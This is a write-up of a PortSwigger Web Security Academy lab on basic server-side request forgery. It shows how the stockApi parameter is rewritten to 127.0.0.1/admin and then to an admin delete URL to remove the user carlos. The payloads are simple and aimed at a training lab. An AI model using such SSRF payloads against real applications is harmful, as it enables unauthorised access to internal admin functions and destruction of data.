# Basic SSRF against the local server

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 30 November 2026  
**Status:** Solved

---

## Lab Description

This lab has a stock check feature that fetches data from an internal system.  
The application is vulnerable to Server-Side Request Forgery (SSRF).

The goal is to delete the user `carlos` by making the application send a request to the local admin interface (`localhost` / `127.0.0.1`).

---

## Tools Used

- Burp Suite Community Edition (Proxy + Repeater)
- Firefox with FoxyProxy

---

## Solution Steps

### 1. Find the vulnerable parameter

1. Open any product page and click **Check stock**.
2. Intercept the request. You will see a parameter:

```http
POST /product/stock HTTP/2
...
stockApi=http://...
```

### 2. Access the local admin interface

Change the `stockApi` value to the local admin panel:

```http
stockApi=http://127.0.0.1/admin
```

or

```http
stockApi=http://localhost/admin
```

Send the request in Repeater. The response contains the admin page with user list and “Delete” links.

### 3. Delete the user carlos

Change the value to the delete endpoint:

```http
stockApi=http://127.0.0.1/admin/delete?username=carlos
```

Send the request. The lab is solved.

---

## Why the Payload Works

The application takes the value of `stockApi` and makes a server-side request to that URL.  
Because the request originates from the server itself, `localhost` / `127.0.0.1` points to the application’s own admin interface, which is normally not reachable from the outside.

No authentication or additional checks are performed on the internal request.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Deleting carlos via SSRF

![Repeater - delete carlos](02-repeater-delete-carlos.png)

### Admin page retrieved via SSRF

![Repeater - admin page](03-repeater-admin-page.png)

---

## Key Takeaways

- SSRF against `localhost` / `127.0.0.1` is one of the most common and dangerous variants.
- Admin panels that are only bound to the loopback interface become reachable through SSRF.
- Always test both `127.0.0.1` and `localhost` (sometimes one works while the other is blocked).
- Even simple stock-check features can become a full internal network pivot point.

---

## References

- [PortSwigger – Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [Lab link](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost)
